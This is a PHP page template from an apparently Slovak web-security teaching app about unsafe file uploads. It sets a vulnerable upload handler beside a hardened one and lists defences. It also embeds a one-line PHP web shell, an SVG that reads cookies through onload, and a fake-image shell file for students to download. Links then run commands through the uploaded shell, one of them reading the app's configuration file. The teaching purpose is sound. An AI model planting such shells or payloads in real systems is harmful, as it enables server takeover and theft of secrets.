<?php
/** @var \Framework\Support\LinkGenerator $link */
/** @var string $mode */
/** @var string|null $message */
/** @var string|null $error */
/** @var string[] $publicFiles */
/** @var string[] $privateFiles */

$title = 'Nebezpečné nahrávanie súborov';
$slide = '61';
require __DIR__ . '/../_Partials/header.php';

$shell = '<?php system($_GET[\'cmd\']); ?>';
$svg = '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)"><circle r="50" cx="50" cy="50" fill="red"/></svg>';
?>
<p>
    Útočník nahrá namiesto obrázka skript (napr. <code>shell.php</code>) a spustí ho cez URL
    <code>/uploads/shell.php?cmd=ls</code>. Pozor aj na SVG s JavaScriptom – po otvorení beží na doméne aplikácie.
</p>

<div class="row g-4">
    <div class="col-lg-6">
        <form method="post" enctype="multipart/form-data" class="card card-body mb-3"
              action="<?= $link->url(['mode' => $mode]) ?>">
            <label class="form-label" for="subor">Profilová fotka</label>
            <div class="input-group">
                <input class="form-control" type="file" id="subor" name="subor" required>
                <button class="btn btn-primary">Nahrať</button>
            </div>
            <div class="small mt-3">Vytvoriť testovací súbor (stiahne sa do počítača, potom ho nahrajte):
                <a class="payload" href="#" data-name="shell.php" data-type="application/x-php"
                   data-content="<?= e($shell) ?>">shell.php</a>
                <a class="payload" href="#" data-name="obrazok.svg" data-type="image/svg+xml"
                   data-content="<?= e($svg) ?>">obrazok.svg (s JavaScriptom)</a>
                <a class="payload" href="#" data-name="shell.php.jpg" data-type="image/jpeg"
                   data-content="<?= e($shell) ?>">shell.php.jpg (falošný obrázok)</a>
            </div>
        </form>

        <?php if ($error) { ?>
            <div class="alert alert-danger"><?= e($error) ?></div>
        <?php } ?>
        <?php if ($message) { ?>
            <div class="alert alert-success"><?= e($message) ?></div>
        <?php } ?>

        <h3 class="h6">Verejný adresár <code>public/uploads/</code> (zraniteľná verzia)</h3>
        <ul class="small">
            <?php if (!$publicFiles) { ?><li class="text-body-secondary">prázdny</li><?php } ?>
            <?php foreach ($publicFiles as $f) {
                $url = App\Configuration::UPLOAD_URL . rawurlencode($f); ?>
                <li>
                    <a href="<?= e($url) ?>" target="_blank"><?= e($f) ?></a>
                    <?php if (str_ends_with(strtolower($f), '.php')) { ?>
                        → <a class="text-danger" href="<?= e($url) ?>?cmd=id" target="_blank">?cmd=id</a>,
                        <a class="text-danger" href="<?= e($url) ?>?cmd=ls%20-la" target="_blank">?cmd=ls -la</a>,
                        <a class="text-danger" href="<?= e($url) ?>?cmd=cat%20../../App/Configuration.php" target="_blank">?cmd=cat ../../App/Configuration.php</a>
                    <?php } ?>
                </li>
            <?php } ?>
        </ul>

        <h3 class="h6">Adresár mimo webrootu <code>data/uploads/</code> (bezpečná verzia)</h3>
        <div class="d-flex flex-wrap gap-2 mb-3">
            <?php if (!$privateFiles) { ?><span class="small text-body-secondary">prázdny</span><?php } ?>
            <?php foreach ($privateFiles as $f) { ?>
                <a href="<?= $link->url('upload.show', ['file' => $f]) ?>" target="_blank">
                    <img src="<?= $link->url('upload.show', ['file' => $f]) ?>" alt="<?= e($f) ?>" class="upload-thumb">
                </a>
            <?php } ?>
        </div>
        <form method="post" action="<?= $link->url('upload.clear', ['mode' => $mode]) ?>">
            <button class="btn btn-sm btn-outline-secondary">Zmazať nahraté súbory</button>
        </form>
    </div>
    <div class="col-lg-6">
        <?php if ($mode === 'vuln') {
            $codeKind = 'vuln';
            $code = <<<'PHP'
$file = $request->file('subor');
// pôvodný názov od používateľa, verejný adresár, žiadna kontrola
$file->store('public/uploads/' . $file->getName());
PHP;
        } else {
            $codeKind = 'safe';
            $code = <<<'PHP'
if ($file->getSize() > 2 * 1024 * 1024) { /* chyba */ }

// typ podľa obsahu (finfo, getimagesize()), nie podľa prípony či MIME z prehliadača
$mime = (new finfo(FILEINFO_MIME_TYPE))->file($file->getFileTempPath());
$allowed = ['image/jpeg' => 'jpg', 'image/png' => 'png', 'image/gif' => 'gif', 'image/webp' => 'webp'];
if (!isset($allowed[$mime]) || getimagesize($file->getFileTempPath()) === false) { /* chyba */ }

// nový náhodný názov, adresár mimo webrootu
$name = bin2hex(random_bytes(16)) . '.' . $allowed[$mime];
$file->store(__DIR__ . '/../../data/uploads/' . $name);

// sťahovanie cez kontrolér:
header('Content-Type: ' . $mime);
header('X-Content-Type-Options: nosniff');
readfile($path);
PHP;
        }
        require __DIR__ . '/../_Partials/code.php';
        ?>
        <div class="alert alert-info small">
            <strong>Ochrana:</strong>
            <ul class="mb-0">
                <li>typ overiť podľa obsahu, whitelist povolených prípon, obmedziť veľkosť,</li>
                <li>uložiť pod novým náhodným názvom, ideálne mimo verejného adresára,</li>
                <li>v adresári s nahratými súbormi zakázať spúšťanie skriptov (konfigurácia servera),</li>
                <li>pri sťahovaní posielať správny <code>Content-Type</code> a <code>X-Content-Type-Options: nosniff</code>,</li>
                <li>pozor na SVG s JavaScriptom a na <code>../</code> v názve súboru.</li>
            </ul>
        </div>
    </div>
</div>
<script>
    document.querySelectorAll('[data-content]').forEach(a => a.addEventListener('click', ev => {
        ev.preventDefault();
        const blob = new Blob([a.dataset.content], {type: a.dataset.type});
        const link = document.createElement('a');
        link.href = URL.createObjectURL(blob);
        link.download = a.dataset.name;
        link.click();
        URL.revokeObjectURL(link.href);
    }));
</script>
